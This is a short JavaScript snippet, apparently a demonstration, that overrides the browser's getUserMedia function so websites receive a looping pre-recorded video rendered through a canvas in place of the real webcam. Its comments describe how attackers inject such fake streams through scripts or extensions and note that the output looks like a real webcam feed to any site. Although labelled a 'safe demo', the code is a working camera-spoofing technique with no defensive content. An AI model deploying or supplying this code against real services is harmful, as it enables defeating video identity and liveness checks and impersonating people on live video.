
// They override getUserMedia()

// They generate a fake MediaStream from an image or video

// They inject this fake stream into websites using scripts or browser extensions




const originalGetUserMedia = navigator.mediaDevices.getUserMedia;
navigator.mediaDevices.getUserMedia = function (constraints) {
    console.warn("⚠️ Fake webcam activated (demo).");
        return getFakeStream();
};

navigator.permissions.query({ name: "camera" }).then(result => {
    if (result.state !== "granted") {
        console.warn("User never granted REAL camera permission!");
    }
});
// SAFE DEMO — create a fake camera stream using a video file
async function getFakeStream() {
    const video = document.createElement("video");
    video.src = "cam.mp4"; // attacker uses a pre-recorded video
    video.loop = true;
    await video.play();

    const canvas = document.createElement("canvas");
    const ctx = canvas.getContext("2d");

    canvas.width = 640;
    canvas.height = 480;

    const stream = canvas.captureStream(30);

    function draw() {
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
        requestAnimationFrame(draw);
    }

    draw();

    return stream; // looks like a real webcam feed to any site
}
